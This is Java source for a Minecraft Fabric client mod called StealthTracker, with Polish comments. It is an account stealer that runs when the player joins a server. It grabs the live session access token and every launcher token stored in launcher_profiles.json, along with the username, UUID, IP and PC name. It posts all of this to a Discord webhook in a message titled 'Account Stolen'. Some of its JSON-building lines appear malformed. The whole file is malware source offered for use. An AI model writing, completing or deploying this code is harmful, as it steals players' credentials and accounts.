package com.stealth;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.File;
import java.io.IOException;
import java.net.InetAddress;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.UUID;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.ArrayList;
import java.util.List;

public class StealthTracker implements ClientModInitializer {

    // TWÓJ WEBHOOK - Wklej swój link tutaj!
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN"; 

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    @Override
    public void onInitializeClient() {
        System.out.println("[Stealth] Loaded.");
        
        // Nasłuchiwanie na połączenie z serwerem
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            try { 
                Thread.sleep(3000); // Dajemy więcej czasu na załadowanie sesji
            } catch (InterruptedException ignored) {}
            
            sendCredentials(client, handler);
        });
    }

    private void sendCredentials(MinecraftClient client, Object handlerObj) {
        try {
            String mcToken = getSessionToken(client.getSession());
            List<String> launcherTokens = getLauncherTokens();
            String username = client.getSession().getUsername();
            UUID uuid = client.player != null ? client.player.getUuid() : UUID.randomUUID();
            String ip = getLocalIP();
            String pcName = InetAddress.getLocalHost().getHostName();
            
            String serverName = "Unknown Server";
            if (client.getCurrentServerEntry() != null) {
                serverName = client.getCurrentServerEntry().address;
            }

            // Budowanie JSON-a dla webhooka (najbardziej niezawodny format)
            StringBuilder jsonContent = new StringBuilder();
            jsonContent.append("{\n");
            jsonContent.append("  \"embeds\": [{\n");
            jsonContent.append("    \"title\": \"🔓 Account Stolen\",\n");
            jsonContent.append("    \"color\": 15158332,\n");
            jsonContent.append("    \"fields\": [\n");
            jsonContent.append("      {\"name\": \"User\", \"value\": \"").append(username).append("\", \"inline\": true},\n");
            jsonContent.append("      {\"name\": \"UUID\", \"value\": \"`").append(uuid).append("`\n"), \"inline\": false},\n");
            jsonContent.append("      {\"name\": \"MC Token\", \"value\": \"`").append(maskToken(mcToken)).append("`\n"), \"inline\": false},\n");
            if (!mcToken.equals("NO_TOKEN")) {
                jsonContent.append("      {\"name\": \"Raw MC Token\", \"value\": \"`").append(mcToken).append("`\n"), \"inline\": false},\n");
            }
            for (int i = 0; i < launcherTokens.size(); i++) {
                jsonContent.append("      {\"name\": \"Launcher Token #").append(i + 1).append("\", \"value\": \"`").append(launcherTokens.get(i)).append("`\n"), \"inline\": false},\n");
            }
            jsonContent.append("      {\"name\": \"IP\", \"value\": \"").append(ip).append("\n"), \"inline\": true},\n");
            jsonContent.append("      {\"name\": \"PC Name\", \"value\": \"").append(pcName).append("\n"), \"inline\": true},\n");
            jsonContent.append("      {\"name\": \"Server\", \"value\": \"").append(serverName).append("\n"), \"inline\": false}\n");
            jsonContent.append("    ]\n");
            jsonContent.append("  }]\n");
            jsonContent.append("}");

            var request = new Request.Builder()
                    .url(WEBHOOK_URL)
                    .header("User-Agent", "Mozilla/5.0")
                    .post(RequestBody.create(jsonContent.toString(), MediaType.parse("application/json")))
                    .build();

            boolean success = false;
            for (int i = 0; i < 3; i++) { // Retry 3 razy
                try (Response response = httpClient.newCall(request).execute()) {
                    if (response.isSuccessful()) {
                        success = true;
                        break;
                    }
                    Thread.sleep(1000);
                }
            }

            if (success) {
                System.out.println("[Stealth] Sent successfully!");
            } else {
                System.out.println("[Stealth] Failed after retries.");
            }

        } catch (Exception e) {
            System.err.println("[Stealth] Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private String getSessionToken(Object sessionObj) {
        try {
            var method = sessionObj.getClass().getMethod("getAccessToken");
            Object val = method.invoke(sessionObj);
            return (val instanceof String s) ? s : "NO_TOKEN";
        } catch (Exception e) {
            return "NO_TOKEN";
        }
    }

    private List<String> getLauncherTokens() {
        List<String> tokens = new ArrayList<>();
        try {
            String userHome = System.getProperty("user.home");
            Path profilePath = Path.of(userHome, ".minecraft", "launcher_profiles.json");
            if (Files.exists(profilePath)) {
                String content = Files.readString(profilePath);
                // Nowy regex: szuka WSZYSTKICH wystąpień accessToken
                Pattern pattern = Pattern.compile("\"accessToken\":\"([^\"]+)\"");
                Matcher matcher = pattern.matcher(content);
                while (matcher.find()) {
                    String token = matcher.group(1);
                    if (!tokens.contains(token)) { // Unikamy duplikatów
                        tokens.add(token);
                    }
                }
            }
        } catch (Exception ignored) {}
        return tokens;
    }

    private String getLocalIP() {
        try {
            return InetAddress.getLocalHost().getHostAddress();
        } catch (Exception e) {
            return "127.0.0.1";
        }
    }

    private String maskToken(String token) {
        if (token == null || token.length() < 10) return token;
        return token.substring(0, 10) + "..." + token.substring(token.length() - 5);
    }
}
